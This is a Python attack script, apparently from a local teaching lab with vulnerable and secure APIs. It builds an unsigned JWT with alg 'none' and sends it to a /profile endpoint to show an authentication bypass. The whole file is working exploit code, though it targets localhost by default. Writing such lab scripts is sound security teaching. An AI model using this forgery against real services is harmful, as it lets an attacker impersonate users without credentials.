"""
attack_2_alg_none_forgery.py

Attack 2: Forge a JWT using alg "none" (no signature at all) and have
the vulnerable server accept it on a protected endpoint (/profile).

The server's decode_token_insecurely() calls jwt.decode() with
verify_signature=False and allows "none" in the algorithms list, so it
never rejects a token that carries no signature.

Run the API first:
    python app_vulnerable.py

Then:
    python attack_2_alg_none_forgery.py
"""

import base64
import json

import os

import requests

# Target defaults to the vulnerable API (5050). For the secure API:
#   TARGET_URL=http://127.0.0.1:5051 python <script>
BASE_URL = os.environ.get("TARGET_URL", "http://127.0.0.1:5050")


def b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def build_alg_none_token(payload: dict) -> str:
    header = {"alg": "none", "typ": "JWT"}
    header_b64 = b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    payload_b64 = b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    # alg "none" tokens have an empty signature segment.
    return f"{header_b64}.{payload_b64}."


def main():
    print("=== Attack 2: Forge token with alg 'none' ===\n")

    forged_payload = {"sub": "alice", "username": "alice", "role": "user"}
    print(f"[*] Crafting unsigned token with payload: {forged_payload}")
    forged_token = build_alg_none_token(forged_payload)
    print(f"[*] Forged alg=none token:\n    {forged_token}\n")

    print("[*] Sending forged token to GET /profile")
    resp = requests.get(
        f"{BASE_URL}/profile",
        headers={"Authorization": f"Bearer {forged_token}"},
    )
    print(f"    GET /profile -> status {resp.status_code}")
    print(f"    body: {resp.text}")

    print()
    if resp.status_code == 200:
        print("[+] SUCCESS: server accepted the unsigned alg='none' token.")
    else:
        print("[-] FAILED: server rejected the forged token.")


if __name__ == "__main__":
    main()
